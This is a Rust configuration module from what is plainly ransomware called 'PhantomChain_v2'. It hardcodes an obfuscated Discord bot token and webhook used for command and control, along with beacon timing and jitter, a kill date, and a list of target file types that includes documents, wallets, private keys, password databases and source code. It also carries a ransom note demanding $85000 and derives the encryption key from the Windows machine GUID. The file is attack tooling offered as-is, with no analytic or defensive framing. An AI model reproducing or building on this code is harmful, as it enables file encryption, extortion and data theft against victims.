use sha2::{Sha256, Digest};

pub struct Config {
    pub discord_bot_token: String,
    pub discord_guild_id: u64,
    pub discord_channel_id: u64,
    pub discord_webhook: String,
    pub encryption_key: [u8; 32],
    pub beacon_interval_ms: u64,
    pub jitter_percent: u8,
    pub kill_date: u64,
    pub target_extensions: Vec<String>,
    pub ransom_note: String,
}

impl Config {
    pub fn load() -> Self {
        Config {
            discord_bot_token: obfstr::obfstr!("MTUyMDkxNTc0NzkzMTY4OTA0MQ.G7uAMS.rL2vuSiZ4Bb4hOD24E8FpjjBVqFZFUhvLw5X6s").to_string(),
            discord_guild_id: 1520914737305751803,
            discord_channel_id: 1520914737305751806,
            discord_webhook: obfstr::obfstr!(
                "https://discord.com/api/webhooks/1520918673676697650/5bs7UCeyufQZmlF8RZTLONBBUm26CHUIk6B0tNSbcun_lTIkY36XiksR-DmBYnbWK7T5"
            ).to_string(),
            encryption_key: Self::derive_key(),
            beacon_interval_ms: 15_000,
            jitter_percent: 30,
            kill_date: 1788220800,
            target_extensions: vec![
                ".doc",".docx",".xls",".xlsx",".ppt",".pptx",".pdf",".txt",
                ".csv",".jpg",".png",".sql",".mdb",".wallet",".key",".pem",
                ".kdbx",".rdp",".ovpn",".py",".cs",".java",".sln",
            ].into_iter().map(String::from).collect(),
            ransom_note: obfstr::obfstr!(
                "YOUR FILES HAVE BEEN ENCRYPTED..PAY $85000\nContact: tp87er@gmail.com\n"
            ).to_string(),
        }
    }

    fn derive_key() -> [u8; 32] {
        let guid = crate::utils::win32::get_machine_guid();
        let mut h = Sha256::new();
        h.update(guid.as_bytes());
        h.update(b"PhantomChain_v2");
        let r = h.finalize();
        let mut k = [0u8; 32];
        k.copy_from_slice(&r);
        k
    }
}
